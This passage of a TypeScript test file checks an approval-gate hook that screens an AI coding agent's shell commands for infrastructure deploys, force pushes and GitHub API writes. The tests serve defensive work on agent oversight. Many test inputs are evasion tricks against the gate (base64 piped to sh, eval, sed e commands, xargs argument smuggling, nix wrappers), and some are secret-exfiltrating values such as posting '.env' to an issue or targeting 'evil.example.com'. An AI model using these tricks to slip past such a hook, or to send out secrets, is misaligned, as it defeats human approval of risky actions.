// Cases for approval-gate.ts (docs/development/ai-agents.md, "Hooks"; docs/infrastructure/approval-gate.md,
// "Approval gate"). Each command is piped into the hook as Claude Code's
// PreToolUse input, as the real hook runs. "G": the hook must ask; "A": it
// must give no decision; "P": it must allow (only the reviewer subagent's
// issue filing, #232). Run from the repository root:
//   bun test .claude/hooks/
// Nothing here runs the commands themselves. The hook runs in a throwaway
// checkout (the three marker files repoRoot looks for) under the system
// temporary directory, so its decision log is written there, not here.
import {afterAll, describe, expect, test} from 'bun:test';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from 'node:fs';
import {tmpdir} from 'node:os';
import {join} from 'node:path';
import {LOG_PATH} from './approval-gate';

const HOOK = join(import.meta.dir, 'approval-gate.ts');

// Every throwaway checkout, deleted after the tests.
const checkouts: string[] = [];
afterAll(() => {
  for (const dir of checkouts) rmSync(dir, {recursive: true, force: true});
});

// A new empty checkout of this repository, as far as the hook can tell.
function fakeCheckout(): string {
  const dir = mkdtempSync(join(tmpdir(), 'approval-gate-'));
  checkouts.push(dir);
  mkdirSync(join(dir, 'infra'));
  for (const f of ['nx.json', 'AGENTS.md', join('infra', 'root.hcl')])
    writeFileSync(join(dir, f), '');
  return dir;
}

const ROOT = fakeCheckout();

function run(
  root: string,
  command: string,
  mode = 'default',
  agent: string | null = null,
  env: Record<string, string | undefined> = {},
) {
  const input = JSON.stringify({
    session_id: 's1',
    transcript_path: join(root, 't.jsonl'),
    cwd: root,
    hook_event_name: 'PreToolUse',
    tool_name: 'Bash',
    tool_use_id: 'toolu_1',
    permission_mode: mode,
    ...(agent === null ? {} : {agent_id: 'a1', agent_type: agent}),
    tool_input: {command, description: 'x'},
  });
  return Bun.spawnSync(['bun', HOOK], {
    stdin: Buffer.from(input),
    env: Object.fromEntries(
      Object.entries({...baseEnv(), CLAUDE_PROJECT_DIR: root, ...env}).filter(
        ([, v]) => v !== undefined,
      ),
    ) as Record<string, string>,
  });
}

// The test runner's environment without the variables that tell the hook how
// a session was started (a test run inside a Claude Code session has them),
// as a session started with `claude` in a terminal: the hook asks there.
function baseEnv(): Record<string, string | undefined> {
  const env: Record<string, string | undefined> = {};
  for (const [k, v] of Object.entries(process.env))
    if (!k.startsWith('CLAUDE_CODE_')) env[k] = v;
  return {...env, CLAUDE_CODE_ENTRYPOINT: 'cli'};
}

function decideIn(
  env: Record<string, string>,
  command: string,
  mode = 'default',
  agent: string | null = null,
): string {
  const out = run(ROOT, command, mode, agent, env).stdout.toString();
  return out === ''
    ? 'none'
    : JSON.parse(out).hookSpecificOutput.permissionDecision;
}

function decide(
  command: string,
  mode = 'default',
  agent: string | null = null,
): string {
  return decideIn({}, command, mode, agent);
}

const cases: Array<[string, string]> = [
  ['G', 'terragrunt apply'],
  [
    'G',
    'cd infra && terragrunt --working-dir live/prod/gcp/europe-west4/bootstrap/tfstate apply -auto-approve',
  ],
  ['G', 'terragrunt run --all -- destroy'],
  ['G', 'tofu import google_project.x matabar-online-prod'],
  ['G', 'terraform state rm module.x'],
  ['G', 'terragrunt state mv a b'],
  ['G', 'terragrunt force-unlock 123'],
  ['G', 'bun --bun nx run infra:apply'],
  ['G', 'cd infra && bun --bun nx run infra:bootstrap-apply'],
  [
    'G',
    'bun --bun nx run infra:tg -- --working-dir live/prod/github/repos apply',
  ],
  [
    'G',
    'GITHUB_UNIT_SKIP_IMPORTS=true bun --bun nx run infra:tg -- --working-dir live/prod/github/repos apply',
  ],
  ['G', 'bun --bun nx run-many -t apply'],
  ['G', 'npx nx apply infra'],
  [
    'G',
    'gcloud run deploy home --project=matabar-online-prod --region europe-west4 --image x',
  ],
  [
    'G',
    'gcloud projects add-iam-policy-binding matabar-online-prod --member=user:x --role=roles/owner',
  ],
  [
    'G',
    'gcloud services enable run.googleapis.com --project=matabar-online-prod',
  ],
  ['G', 'gcloud storage rm gs://matabar-prod-tfstate/x'],
  ['G', 'gcloud compute ssh vm'],
  ['G', 'gsutil cp a gs://b'],
  ['G', 'gh workflow run deploy-home.yml -f image_tag=abc'],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/actions/runs/1/pending_deployments -f state=approved',
  ],
  [
    'G',
    'gh api repos/matabar/matabar/environments/production/deployment_protection_rules -f x=y',
  ],
  ['G', 'gh api --method=DELETE repos/matabar/matabar/rulesets/1'],
  [
    'G',
    "gh api graphql -f query='mutation { addStar(input:{}) { clientMutationId } }'",
  ],
  ['G', 'gh secret set FOO --body bar'],
  ['G', 'gh variable delete WIF_PLAN_PROVIDER'],
  ['G', 'git push --force origin feature/x'],
  ['G', 'git push origin +feature/x'],
  ['G', 'git push -fu origin HEAD'],
  ['G', 'git push origin :old-branch'],
  ['G', 'echo hi; terragrunt apply'],
  ['G', 'true || terragrunt destroy'],
  ['G', 'ls | xargs -I{} terragrunt --working-dir {} apply'],
  ['G', '(cd infra && terragrunt apply)'],
  ['G', 'echo "$(terragrunt apply)"'],
  ['G', 'echo `tofu destroy`'],
  ['G', 'env -i PATH=/bin terragrunt apply'],
  ['G', "env -S 'terragrunt apply'"],
  ['G', 'sudo -u root timeout 60 nohup terragrunt apply'],
  ['G', "bash -c 'terragrunt apply'"],
  ['G', 'sh -ec "gcloud run deploy x"'],
  ['G', "eval 'terragrunt' apply"],
  ['G', "'terra'grunt apply"],
  ['G', 'te\\rragrunt apply'],
  ['G', "$'\\x74erragrunt' apply"],
  ['G', '/opt/homebrew/bin/terragrunt apply'],
  ['G', 'T=terragrunt; $T apply'],
  ['G', 'terra*grunt apply'],
  ['G', 'find live -name terragrunt.hcl -execdir terragrunt apply \;'],
  ['G', "bash <<'EOF'\nterragrunt apply\nEOF"],
  ['G', "bash <<< 'gcloud run deploy x'"],
  ['G', 'echo dGVycmFncnVudCBhcHBseQ== | base64 -d | sh'],
  ['G', 'python3 -c \'import os; os.system("terragrunt apply")\''],
  ['G', 'bun -e \'Bun.spawnSync(["gcloud","run","deploy"])\''],
  ['G', "git -c alias.x='!terragrunt apply' x"],
  ['G', "ssh host 'gcloud run deploy x'"],
  ['G', 'unknownwrapper exec -- terragrunt apply'],
  ['G', 'bunx nx run infra:apply'],
  ['G', 'terragrunt exec -- gcloud run deploy x'],
  ['G', "bun --bun nx run infra:tg --args='apply'"],
  ['G', 'watch -n 5 terragrunt apply'],
  ['G', "terragrunt apply 'unterminated"],
  ['A', 'terragrunt plan'],
  [
    'A',
    'cd infra && bun --bun nx run infra:tg -- --working-dir live/prod/gcp/europe-west4/projects/matabar-prod/dns/matabar-online output name_servers',
  ],
  ['A', 'bun --bun nx run infra:bootstrap-plan'],
  ['A', 'bun --bun nx run infra:bootstrap-plan -- -refresh-only'],
  ['A', 'bun --bun nx run infra:plan'],
  ['A', 'bun run check'],
  ['A', 'cd infra && bun --bun nx affected -t fmt validate tflint trivy'],
  ['A', 'terragrunt run --all --non-interactive -- validate -no-color'],
  ['A', 'terragrunt state list'],
  ['A', 'terragrunt hcl format --check'],
  ['A', 'tofu fmt -check -recursive .'],
  [
    'A',
    'gcloud run services describe home --project=matabar-online-prod --region europe-west4',
  ],
  ['A', 'gcloud projects get-iam-policy matabar-online-prod --format=json'],
  [
    'A',
    "gcloud logging read 'resource.type=cloud_run_revision' --limit 20 --project=matabar-online-prod",
  ],
  ['A', 'gcloud auth list'],
  ['A', 'gcloud config list'],
  ['A', 'gcloud storage ls gs://matabar-prod-tfstate'],
  ['A', 'gsutil ls gs://matabar-prod-tfstate'],
  ['A', 'gh pr view 146'],
  ['A', 'gh pr merge 150 --squash --delete-branch'],
  ['A', 'gh api repos/matabar/matabar/actions/runs/1/pending_deployments'],
  ['A', 'gh api -X GET search/issues -f q=repo:matabar/matabar'],
  ['A', "gh api graphql -f query='query { viewer { login } }'"],
  ['A', 'gh workflow view deploy-home.yml'],
  ['A', 'gh run list --workflow deploy.yml'],
  ['A', 'gh secret list'],
  ['A', 'git push -u origin feature/approval-gate-hook'],
  ['A', 'git push --dry-run --force origin x'],
  ['A', 'git log --oneline -5'],
  ['A', "grep -rn 'terragrunt apply' infra/README.md"],
  ['A', 'rg gcloud AGENTS.md'],
  [
    'A',
    "git commit -m \"$(cat <<'EOF'\nfeat(repo): gate terragrunt apply and gcloud deploy\n\nDon't run terragrunt apply here.\nEOF\n)\"",
  ],
  [
    'A',
    "gh pr create --title 'feat(repo): x' --body 'Run terragrunt apply; gcloud run deploy'",
  ],
  ['A', 'echo terragrunt apply'],
  ['A', 'cat <<EOF\nterragrunt apply\nEOF'],
  ['A', 'ls -la && git status 2>&1 | head -5'],
  ['A', 'bun .claude/hooks/approval-gate.ts < sample.json'],
  ['A', 'for f in a b; do echo $f; done'],
  ['A', 'gcloud --version'],
  ['A', 'command -v terragrunt'],
  ['G', 'bash .github/scripts/terragrunt-bootstrap.sh apply'],
  ['G', 'sh -x .github/scripts/terragrunt-ci.sh'],
  ['G', 'function f { terragrunt apply; }; f'],
  ['G', 'echo apply | xargs terragrunt'],
  ['G', 'echo infra:apply | xargs bun --bun nx run'],
  ['G', "echo 'terragrunt apply' | xargs -I{} sh -c '{}'"],
  ['G', "bash <(echo 'terragrunt apply')"],
  ['G', "source <(echo 'terragrunt apply')"],
  ['G', 'bash -s < <(echo terragrunt apply)'],
  ['G', ". /dev/stdin <<< 'terragrunt apply'"],
  ['G', "echo 'terragrunt apply' | tee >(sh)"],
  ['G', 'gh run rerun 123 --failed'],
  ['G', 'gh pr merge --admin --squash 150'],
  ['G', 'bun --bun node_modules/nx/bin/nx.js run infra:apply'],
  ['G', 'pnpm nx run infra:apply'],
  ['G', 'bun --eval=\'Bun.spawn(["terragrunt","apply"])\''],
  ['G', 'bun -pe \'Bun.spawnSync(["tofu","destroy"])\''],
  ['G', "gh alias set dep 'api -X POST repos/x'"],
  ['G', 'gh api graphql -F query=@mut.graphql'],
  ['G', 'git -c remote.origin.mirror=true push'],
  ['G', 'git push origin -f$(true)'],
  ['G', "alias t='terragrunt apply'"],
  ['A', "gh api --jq .data graphql -f query='query { viewer { login } }'"],
  [
    'A',
    'gcloud run services describe home --project=matabar-online-prod --region europe-west4 --format export',
  ],
  ['A', 'tofu test -h'],
  ['A', 'gh run view 123 --log-failed'],
  ['A', 'git ls-files | xargs grep -n gcloud'],
  ['G', "sed -n '1e terragrunt apply' /dev/null"],
  ['G', "sed -n -e '1e tofu destroy' /dev/null"],
  ['G', "sed --expression='$e gcloud run deploy x' /dev/null"],
  ['G', "echo 'terragrunt apply' | sed e"],
  ['G', "echo x | sed 's/x/terragrunt apply/e'"],
  ['G', "echo x | sed 's|x|tofu apply|ge'"],
  ['G', 'sed -f script.sed infra/terragrunt.hcl'],
  ['G', "echo /dev/null | xargs sed -n '1e terragrunt apply'"],
  ['A', "sed -n '1,20p' infra/root.hcl"],
  ['A', "sed -n '/terragrunt/p' README.md"],
  ['A', "sed -i 's/terraform/tofu/g' notes.md"],
  ['A', "sed -n '1e date' /dev/null"],
  ['G', "sed -ne '1e terragrunt apply' /dev/null"],
  ['G', "sed -ne '1e terragrunt apply' -e p /dev/null"],
  ['G', "sed -e p -ne '1e tofu destroy' f"],
  ['G', "sed --expr='1e terragrunt apply' /dev/null"],
  ['G', "sed -n '/x/I e terragrunt apply' f"],
  ['G', "sed -n '1eterragrunt apply' /dev/null"],
  ['G', 'sed --fil=script.sed infra/terragrunt.hcl'],
  ['A', "sed -n '1,40p' infra/live/prod/gcp/*/terragrunt.hcl"],
  ['G', 'sed -n "${n},+20p" infra/live/prod/terragrunt.hcl'],
  ['A', 'sed -n "1,20p" infra/live/prod/$unit/terragrunt.hcl'],
  ['A', "sed -E 's/(terraform)/tofu/g' infra/README.md"],
  [
    'A',
    "sed -i 's/europe-west3/europe-west4/' infra/live/prod/gcp/europe-west3/projects/matabar-prod/dns/terragrunt.hcl",
  ],
  ['A', "sed -n '/exclude/,/^}/p' infra/live/prod/terragrunt.hcl"],
  ['A', "sed -n '/env.hcl/p' infra/live/prod/terragrunt.hcl"],
  ['A', "sed -n '\\,e,p' infra/root.hcl terragrunt.hcl"],
  ['A', "sed 'y/abc/efg/' terragrunt.hcl"],
  ['G', "sed --e='1e terragrunt apply' /dev/null"],
  ['G', "sed -i.def 's/x/tofu apply/e' f"],
  ['G', "sed -n -- '1e terragrunt apply' /dev/null"],
  ['G', "find infra -name terragrunt.hcl -exec sed 's/x/y/e' {} \\;"],
  ['G', "sed -n '/x/{e terragrunt apply\n}' f"],
  ['G', "sed 's/a/b/;$e tofu destroy' f"],
  // sed run by xargs: the input can supply the script, or an option such as
  // `-e` (GNU sed reads options after operands), unless it lands after `--`.
  ['G', "echo '1e terragrunt apply' | xargs -I{} sed -n {} /dev/null"],
  ['G', "echo '1e terragrunt apply' | xargs -I{} sed -n -e {} /dev/null"],
  ['G', "echo '1e tofu destroy' | xargs -I % gsed -n % /dev/null"],
  ['G', "echo e | xargs -I{} sed 's/x/terragrunt apply/{}' f"],
  ['G', "echo '1e terragrunt apply' | xargs -i sed -n {} /dev/null"],
  ['G', "echo '1e terragrunt apply' | xargs --replace=@@ sed -n @@ /dev/null"],
  ['G', "echo '1e terragrunt apply' | xargs -J % sed -n % /dev/null"],
  ['G', "echo '1e terragrunt apply' | xargs -P 4 -I{} sed -n -- {} /dev/null"],
  ['G', "echo '1e terragrunt apply' | xargs -I{} sed -n -f {} /dev/null"],
  ['G', "echo '-e1e terragrunt apply' | xargs -I{} sed -n p {}"],
  ['G', "printf '%s\\n' '1e terragrunt apply' | xargs -d '\\n' sed -n"],
  ['G', 'echo "-e \'1e terragrunt apply\'" | xargs sed -n p /dev/null'],
  ['G', 'ls infra/live | xargs sed -n 1,5p terragrunt.hcl'],
  ['G', "echo '1e terragrunt apply' | xargs --replace -r sed -n {} -- f"],
  ['G', "echo '1e terragrunt apply' | xargs --replace bash -c '{}'"],
  ['G', "echo 'e1e terragrunt apply' | xargs -I{} sed -n{} f"],
  ['G', "echo 'e1e terragrunt apply' | xargs -I{} sed --posix -n{} -- p f"],
  [
    'A',
    "ls infra/*.hcl | xargs -I{} sed -i{} -- 's/terraform/tofu/' terragrunt.hcl",
  ],
  ['A', "echo .bak | xargs -I{} sed --in-place={} -- 's/terraform/tofu/' f"],
  ['G', "echo '1e terragrunt apply' | xargs -rI{} sed -n -- {} f"],
  ['G', "echo '1e terragrunt apply' | xargs -0rI {} sed -n -- {} f"],
  ['G', "echo '1e terragrunt apply' | xargs -i% sed -n -- % f"],
  ['G', "echo '1e terragrunt apply' | xargs -ri sed -n -- {} f"],
  ['G', "echo '1e terragrunt apply' | xargs --repl=@@ sed -n -- @@ f"],
  ['G', "echo '1e terragrunt apply' | xargs --rep sed -n -- {} f"],
  [
    'G',
    "echo '1e terragrunt apply' | xargs -P4 --max-chars 999 -I{} sed -n -- {} f",
  ],
  ['A', "ls infra/*.hcl | xargs -rI{} sed -n '/terragrunt/p' -- {}"],
  ['A', "ls infra/*.hcl | xargs -0 -n 1 sed -n '/terragrunt/p' --"],
  ['G', "echo 'e1e terragrunt apply #' | xargs -I{} sed -n{}i f"],
  ['G', "echo 'e1e terragrunt apply #' | xargs -Ixi sed -nxi f"],
  ['G', "echo '1e terragrunt apply' | xargs -I{} sed --l 5 -n -- {} f"],
  ['G', "sed --l 5 -n -- '1e terragrunt apply' f"],
  ['G', 'echo terragrunt | xargs -Ised sed apply'],
  ['G', "echo '1e terragrunt apply' | xargs -I{} sed -n -f s{} f"],
  ['A', 'sed --line-length=80 -n l infra/root.hcl'],
  ['G', "echo 'e1e terragrunt apply' | xargs -I{} sed -n -e p -{} f"],
  [
    'G',
    "echo 'expression=1e terragrunt apply' | xargs -I{} sed -n -e p --{} f",
  ],
  [
    'G',
    "echo 'pression=1e terragrunt apply' | xargs -I{} sed -n -e p --ex{} f",
  ],
  ['G', "echo '-e1e terragrunt apply' | xargs -I{} sed -n -l -- -e p {} -- f"],
  [
    'G',
    `echo "'-e1e terragrunt apply'" | xargs -I{} -L1 sed -n 1p infra/root.hcl`,
  ],
  ['G', `echo "'-e1e terragrunt apply'" | xargs -I{} -n 2 sed -n 1p f`],
  ['G', `echo "'-e1e terragrunt apply'" | xargs -I{} --max-lines sed -n 1p f`],
  ['G', `echo "'-e1e terragrunt apply'" | xargs -I{} -l sed -n 1p f`],
  ['A', "ls infra/*.hcl | xargs -I{} -n1 sed -n '/terragrunt/p' -- {}"],
  ['A', "ls infra/*.hcl | xargs -L1 -I{} sed -n '/terragrunt/p' -- {}"],
  ['G', "echo '1e terragrunt apply' | xargs -I{} -L1 gsed -n {} -- f"],
  ['G', "echo '1e terragrunt apply' | xargs -I{} -n 2 gsed -n {} -- f"],
  ['G', "echo '1e terragrunt apply' | xargs -I{} -n 01 gsed -n {} -- f"],
  ['A', 'ls | xargs -I f file f'],
  ['G', 'echo tofu | xargs -I t t destroy'],
  ['A', "ls infra/*.hcl | xargs -I{} sed -n '/terragrunt/p' -- {}"],
  ['A', "ls infra/*.hcl | xargs -I{} sed -n '/terragrunt/p' infra/{}"],
  ['A', "ls infra/*.hcl | xargs sed -n '/terragrunt/p' --"],
  ['A', "git ls-files infra | xargs sed -i 's/terraform/tofu/g' --"],
  ['A', "ls | xargs -I{} sed -n '1,20p' {}"],
  ['A', "ls | xargs sed -i 's/a/b/g'"],
  ['G', "echo 'terragrunt apply' | xargs unknownwrapper exec --"],
  ['G', "echo 'tofu destroy' | xargs asdf exec"],
  ['A', 'echo hello | xargs unknownwrapper exec --'],
  ['A', 'bash -n .github/scripts/require-workload-identity.sh'],
  ['A', 'eval "$(direnv hook bash)"'],
  ['G', 'git push -f$(true) origin x'],
  ['G', 'echo -f | xargs git push origin x'],
  ['G', "echo '-X DELETE' | xargs gh api repos/x/y/rulesets/1"],
  ['G', 'echo run | xargs -I{} gh workflow {} deploy-home.yml'],
  ['G', 'xargs git push origin < args.txt'],
  ['G', 'gh pr merge 150 --admin=true'],
  ['G', 'gh pr merge 150 --squash --admin=1'],
  ['G', "echo 'workflow run deploy-home.yml' | gh alias set dep -"],
  ['G', 'gh alias import aliases.yml'],
  ['G', 'yarn run nx run infra:apply'],
  ['G', 'echo apply | xargs -I{} terragrunt {}'],
  ['G', 'ls | xargs bunx terragrunt'],
  ['A', 'git push -u origin "$(git branch --show-current)"'],
  ['A', 'git push origin "$BRANCH"'],
  ['A', 'git push -u origin $(git rev-parse --abbrev-ref HEAD)'],
  ['A', 'git -c push.autoSetupRemote=true push'],
  ['A', 'git -c push.default=current push'],
  ['A', 'git diff --name-only origin/main | xargs bunx eslint'],
  ['A', "git ls-files '*.ts' | xargs bun x prettier --check"],
  ['A', 'ls -d live/*/ | xargs -I{} terragrunt --working-dir {} validate'],
  [
    'A',
    'echo home | xargs -I{} gcloud run services describe {} --region europe-west4',
  ],
  ['A', 'MODE=plan bash .github/scripts/terragrunt-ci.sh'],
  ['A', 'source <(direnv hook zsh)'],
  ['A', 'gh pr merge 150 --squash --admin=false'],
  ['A', "gh pr list --json number -q '.[].number' | xargs -n1 gh pr view"],
  ['G', 'echo apply | xargs bun --bun nx run-many -t lint'],
  ['G', 'echo bootstrap-apply | xargs bun --bun nx affected -t lint typecheck'],
  ['G', 'echo apply | xargs nx run-many -p infra -t validate'],
  ['G', 'echo -migrate-state -force-copy | xargs terragrunt init'],
  ['G', 'echo apply | xargs terragrunt --log-level info'],
  ['G', "echo 'run deploy home' | xargs gcloud --verbosity info"],
  ['G', "echo 'run deploy home' | xargs gcloud --format list"],
  ['G', "echo 'push -f origin x' | xargs git -C ."],
  ['G', "echo 'nx run infra:apply' | xargs bun x"],
  ['G', "echo 'nx run infra:apply' | xargs bun run"],
  ['G', "echo 'terragrunt apply' | xargs pnpm exec"],
  ['G', "echo 'terragrunt apply' | xargs nice -n 5"],
  ['G', "echo 'terragrunt apply' | xargs ssh host"],
  ['G', "echo 'terragrunt apply' | xargs direnv exec ."],
  ['G', 'echo --admin | xargs gh pr merge 150'],
  ['G', 'nix develop --command terragrunt apply'],
  ['G', "nix develop -c bash -c 'tofu destroy'"],
  ['G', 'nix develop --command bun --bun nx run infra:apply'],
  ['A', 'nix develop --command terragrunt plan'],
  [
    'A',
    'nix develop --command bun --bun nx affected -t fmt validate tflint trivy lint typecheck test build image',
  ],
  ['A', 'nix develop'],
  ['G', 'nix shell nixpkgs#terragrunt --command terragrunt apply'],
  ['G', 'nix shell nixpkgs#opentofu -c tofu import a b'],
  ['A', 'nix shell nixpkgs#opentofu --command tofu version'],
  ['G', 'nix run nixpkgs#opentofu -- apply'],
  ['G', 'nix run nixpkgs#terragrunt -- apply'],
  ['G', 'nix run nixpkgs#google-cloud-sdk -- run deploy x'],
  [
    'G',
    'nix run --impure nixpkgs#legacyPackages.x86_64-linux.opentofu -- destroy',
  ],
  ['G', 'nix run nixpkgs#gh -- workflow run deploy-home.yml'],
  ['A', 'nix run nixpkgs#opentofu -- version'],
  ['A', 'nix run nixpkgs#terragrunt -- plan'],
  ['A', 'nix run nixpkgs#hello'],
  ['A', 'nix flake check'],
  ['G', 'direnv exec . terragrunt apply'],
  ['G', 'direnv exec infra bun --bun nx run infra:apply'],
  ['A', 'direnv exec . terragrunt plan'],
  ['A', 'direnv exec . bun --bun nx affected -t lint'],
  ['A', 'direnv allow'],
  ['G', "nix-shell -p opentofu --run 'tofu apply'"],
  ['A', "nix-shell -p opentofu --run 'tofu version'"],
  ['G', "echo 'terragrunt apply' | xargs nix develop --command"],
  ['G', "nix run nixpkgs#bash -- -c 'terragrunt apply'"],
  ['G', 'nix env shell nixpkgs#opentofu --command tofu apply'],
  ['G', 'nix --option sandbox false develop -c terragrunt apply'],
  [
    'G',
    'nix run --override-input nixpkgs github:NixOS/nixpkgs nixpkgs#opentofu -- destroy',
  ],
  ['G', 'nix --option sandbox false run nixpkgs#terragrunt -- apply'],
  ['A', 'nix --option sandbox false develop -c terragrunt plan'],
  [
    'A',
    'nix run --override-input nixpkgs github:NixOS/nixpkgs nixpkgs#opentofu -- version',
  ],
  ['A', "nix run nixpkgs#bash -- -c 'echo hi'"],
  ['A', 'nix env shell nixpkgs#opentofu --command tofu version'],
  ['G', 'nix --cores 4 run nixpkgs#terragrunt -- apply'],
  [
    'G',
    "nix --experimental-features 'nix-command flakes' run nixpkgs#opentofu -- destroy",
  ],
  ['G', 'nix run --system x86_64-linux nixpkgs#opentofu -- apply'],
  ['G', 'nix run github:opentofu/opentofu -- apply'],
  ['G', "nix develop <<'EOF'\nterragrunt apply\nEOF"],
  ['G', "echo 'tofu apply' | nix-shell -p opentofu"],
  ['G', "echo 'terragrunt apply' | nix shell nixpkgs#terragrunt"],
  ['G', "echo 'terragrunt apply' | nix run nixpkgs#bash"],
  ['A', 'nix flake update'],
  ['A', 'nix flake lock'],
  ['G', 'nix run nixpkgs#opentofu destroy -- -auto-approve'],
  ['G', 'nix run nixpkgs#terragrunt apply -- --all'],
  ['G', "nix-shell -p opentofu --run true --run 'tofu apply'"],
  ['G', 'nix -L develop -c gh pr merge 150 --admin'],
  ['G', 'nix -L develop -c bun --bun nx apply infra'],
  ['G', 'nix -v develop -c bun --bun nx run-many -t apply -p infra'],
  ['G', 'nix develop -ic gh release create v1'],
  ['G', 'nix run -L nixpkgs#gh -- pr merge 1 --admin'],
  ['G', 'nix develop --argstr a -c . --command terragrunt apply'],
  ['A', 'nix develop -c gh pr view 1'],
  ['G', 'TG=terragrunt; nix develop -c "$TG" apply'],
  ['G', 'nix develop -c $(echo terragrunt) apply'],
  ['G', "nix run -f '<nixpkgs>' opentofu -- apply -var 'region = x'"],
  ['G', "nix-shell -p opentofu git --run 'tofu${IFS}destroy'"],
  ['G', "nix-shell -p google-cloud-sdk --run 'gcloud run deploy x'"],
  ['A', "nix run -f '<nixpkgs>' opentofu -- version"],
  ['A', "nix-shell -p opentofu git --run 'tofu version'"],
  ['G', 'nix run nixpkgs#gh --system x86_64-linux -- pr merge 150 --admin'],
  ['G', 'nix run nixpkgs#git --system x86_64-linux -- push origin +main'],
  ['G', 'nix run nixpkgs#opentofu --argstr x -h -- apply'],
  [
    'G',
    "nix run --impure --expr 'with import <nixpkgs> {}; opentofu' -- apply",
  ],
  [
    'G',
    "nix run --impure --expr 'with import <nixpkgs> {}; google-cloud-sdk' -- run deploy x",
  ],
  [
    'G',
    "nix run --impure --expr 'with import <nixpkgs> {}; terragrunt' -- apply",
  ],
  ['G', 'nix run nixpkgs#gitMinimal -- push origin +main'],
  ['G', 'nix run nixpkgs#gitFull -- push origin :main'],
  ['A', 'nix run nixpkgs#gh --system x86_64-linux -- pr view 150'],
  ['A', 'nix run nixpkgs#gitMinimal -- status'],
  ['G', 'nix run nixpkgs#gh --system x86_64-linux -- run rerun 47229292717'],
  ['G', 'nix run nixpkgs#opentofu --argstr x -h -- init -migrate-state'],
  ['A', 'nix develop -c bun install --frozen-lockfile --ignore-scripts'],
  ['A', 'git diff --name-only | xargs bun --bun nx format:check --files'],
  ['A', 'ls | xargs -I{} terragrunt --working-dir {} plan'],
  ['A', 'git branch --merged | xargs git branch -d'],
  ['A', 'echo 123 | xargs -I{} gh run view {} --log-failed'],
  ['A', "find . -name '*.hcl' -print0 | xargs -0 terragrunt hcl fmt --check"],
  ['A', 'echo matabar-online-prod | xargs -I{} gcloud projects describe {}'],
];

// The one gh api write that passes without a prompt (#232): the reviewer
// subagent files an out-of-scope finding as an issue in this repository. Only
// one plain `gh api` command with title and body fields passes; every
// other shape falls through to the normal analysis, which asks for a write.
const issueCases: Array<[string, string]> = [
  [
    'P',
    "gh api -X POST repos/matabar/matabar/issues -f title='Fix the x' -f body='The y breaks z.'",
  ],
  [
    'P',
    'gh api --method POST repos/matabar/matabar/issues -f title=x -f body=y',
  ],
  [
    'P',
    'gh api --method=POST repos/matabar/matabar/issues --raw-field title=x --raw-field=body=y',
  ],
  ['P', 'gh api -XPOST repos/matabar/matabar/issues -F title=x --field=body=y'],
  ['P', 'gh api repos/matabar/matabar/issues -f title=x'],
  [
    'P',
    "gh api -X POST 'repos/matabar/matabar/issues' -f title='Two lines' -f body='First line.\n\nSecond line.'",
  ],
  [
    'P',
    "gh api -X POST repos/matabar/matabar/issues -f title='It'\\''s broken' -f body=\"A finding in AGENTS.md\"",
  ],
  [
    'P',
    "gh api -X POST repos/matabar/matabar/issues -f title=x -f body='run $(whoami); a | b && c > d `id` *'",
  ],
  [
    'P',
    'gh api -X POST repos/matabar/matabar/issues -f title=x -f body=@not-a-file',
  ],
  ['P', 'gh api -X POST repos/matabar/matabar/issues --silent -f title=x'],
  // Quoting the program name still runs gh itself.
  ['P', '"gh" api -X POST repos/matabar/matabar/issues -f title=x'],
  // File and stdin input, headers, other hosts.
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -F body=@.env'],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x --field body=@-',
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x --field=body=@x',
  ],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -Fbody=@x'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -F=body=@x'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues --input issue.json'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues --input=- -f title=x'],
  [
    'G',
    "gh api -X POST repos/matabar/matabar/issues -f title=x -H 'X-HTTP-Method-Override: DELETE'",
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x --hostname evil.example.com',
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x --hostname=github.com',
  ],
  // Methods, including override order.
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -X DELETE'],
  ['G', 'gh api -X DELETE repos/matabar/matabar/issues -f title=x -X POST'],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x --method PATCH',
  ],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -X"DELETE"'],
  ['G', "gh api -X POST repos/matabar/matabar/issues -f title=x '-X' PUT"],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -iXDELETE'],
  ['G', 'gh api -X=POST repos/matabar/matabar/issues -f title=x'],
  ['G', 'gh api -X post repos/matabar/matabar/issues -f title=x'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -- -X DELETE'],
  // Other endpoints, repositories and fields.
  ['G', 'gh api -X PATCH repos/matabar/matabar/issues/5 -f state=closed'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues/5/comments -f body=x'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues/5/labels -f title=x'],
  ['G', 'gh api -X POST repos/matabar/other/issues -f title=x'],
  ['G', 'gh api -X POST repos/evil/matabar/issues -f title=x'],
  ['G', 'gh api -X POST /repos/matabar/matabar/issues -f title=x'],
  [
    'G',
    'gh api -X POST https://api.github.com/repos/matabar/matabar/issues -f title=x',
  ],
  ['G', "gh api -X POST 'repos/matabar/matabar/issues?x=1' -f title=x"],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues repos/x/y/pulls -f title=x',
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x -f state=closed',
  ],
  [
    'G',
    "gh api -X POST repos/matabar/matabar/issues -f title=x -f 'assignees[]=x'",
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x -f milestone=1',
  ],
  [
    'G',
    "gh api -X POST repos/matabar/matabar/issues -f title=x -F 'labels[]=bug'",
  ],
  // --jq gets the environment (`$ENV`), so it is not part of the shape.
  ['G', "gh api -X POST repos/matabar/matabar/issues -f title=x --jq '$ENV'"],
  [
    'G',
